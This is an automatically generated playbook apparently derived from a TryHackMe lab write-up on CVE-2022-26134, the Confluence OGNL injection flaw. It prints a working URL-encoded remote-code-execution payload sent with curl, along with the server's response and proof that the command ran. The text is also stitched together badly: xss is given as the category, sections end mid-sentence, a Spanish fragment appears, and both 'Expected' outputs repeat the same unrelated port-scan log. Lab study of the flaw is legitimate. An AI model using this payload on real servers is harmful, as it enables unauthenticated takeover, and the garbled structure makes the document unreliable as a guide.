# Atlassian, CVE 2022 26134

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-849901D3EACF7011`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Atlassian, CVE-2022-26134.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Atlassian,%20CVE-2022-26134.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Atlassian, CVE 2022 26134.md
**Difficulty:** 

## Description

On May the 30th, 2022, an organisation named Volexity identified an un-authenticated RCE vulnerability (scoring 9.8 on NIST) within Atlassian's Confluence Server and Data Center editions. Confluence is a collaborative documentation and project management framework for teams. Confluence helps track project status by offering a centralised workspace for members. The following versions of Confluence are vulnerable to this CVE: 1.3.0 -> 7.4.17 7.13.0 -> 7.13.7 7.14.0 -> 7.14.3 7.15.0 -> 7.15.2 7.16.0 -> 7.16.4 7.17.0 -> 7.17.4 7.18.0 -> 7.18.1 You can view the NIST entry for CVE-2022-26134 here. Confluence es un software de colaboración en equipo. Escrito en Java y utilizado principalmente en en

## Concept

Common Vulnerabilities and Exposures (CVE), this term is given to a publicly disclosed vulnerability This CVE uses a vulnerability within the OGNL (Object-Graph Navigation Language) expression language for Java (surprise, surprise ... it's Java). OGNL is used for getting and setting properties of Java objects, amongst many other things. For example, OGNL is used to bind front-end elements such as text boxes to back-end objects and can be used in Java-based web applications such as Confluence. We can see how OGNL is used in the screenshot below. Values are input to a web form, where these values will be stored into objects within the application: _Thanks to Journaldev.com for this example of

## Objective

Reproduce the documented solution for Atlassian, CVE 2022 26134 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)

## Tools

nmap, curl, python, strings, file, git

## Phases

### exploitation: Exploitation

We can abuse the fact that OGNL can be modified; we can create a payload to test and check for exploits. In order to exploit this vulnerability within OGNL, we need to make an HTTP GET request and place our payload within the URI. For example, we can instruct the Java runtime to execute a command such as creating a file on the server: ${@java.lang.Runtime@getRuntime().exec("touch /tmp/thm/")}/ . This will need to be URL encoded, like the following snippet below. You can use this website to help

Documented artifact:
cmnatic@thm-cve-2022-26134:~$ curl -v http://localhost:8090/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22touch%20/tmp/thm%22%29%7D/
*   Trying 127.0.0.1:8090...
* TCP_NODELAY set
* Connected to localhost (127.0.0.1) port 8090 (#0)
> GET /%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22touch%20/tmp/thm%22%29%7D/ HTTP/1.1
> Host: localhost:8090
> User-Agent: curl/7.68.0
> Accept: */*
>
* Mark bundle as not supporting multiuse
< HTTP/1.1 302
< X-ASEN: SEN-L18512764
< X-Confluence-Request-Time: 1656845716316
< Set-Cookie: JSESSIONID=761E9FA42B315225C0B84B0BAC92B2B3; Path=/; HttpOnly
< X-XSS-Protection: 1; mode=block
< X-Content-Type-Options: nosniff
< X-Frame-Options: SAMEORIGIN
< Content-Security-Policy: frame-ancestors 'self'
< Location: /login.action?os_destination=%2F%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22touch+%2Ftmp%2Fthm%22%29%7D%2Findex.action&permissionViolation=true
< Content-Type: text/html;charset=UTF-8
< Content-Length:

**Expected:** ┌──(kali㉿kali)-[~]
└─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A -Pn
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
😵 https://admin.tryhackme.com

[~] The config file is expected to be at "/home/kali/.rustscan.toml"
[~] Automatically increasing ulimit value to 5500.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:22
Open {target_ip}:8090
Open {target_ip}:8091
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p {{port}} {{ip}}")

Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times may

### exploitation: Exploitation (command 2)

We can abuse the fact that OGNL can be modified; we can create a payload to test and check for exploits. In order to exploit this vulnerability within OGNL, we need to make an HTTP GET request and place our payload within the URI. For example, we can instruct the Java runtime to execute a command such as creating a file on the server: ${@java.lang.Runtime@getRuntime().exec("touch /tmp/thm/")}/ . This will need to be URL encoded, like the following snippet below. You can use this website to help

Documented artifact:
cmnatic@thm-cve-2022-26134:~$ ls /tmp
hsperfdata_confluence
thm
snap.lxd

**Expected:** ┌──(kali㉿kali)-[~]
└─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A -Pn
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
😵 https://admin.tryhackme.com

[~] The config file is expected to be at "/home/kali/.rustscan.toml"
[~] Automatically increasing ulimit value to 5500.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:22
Open {target_ip}:8090
Open {target_ip}:8091
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p {{port}} {{ip}}")

Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times may

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Atlassian, CVE-2022-26134.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Atlassian,%20CVE-2022-26134.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
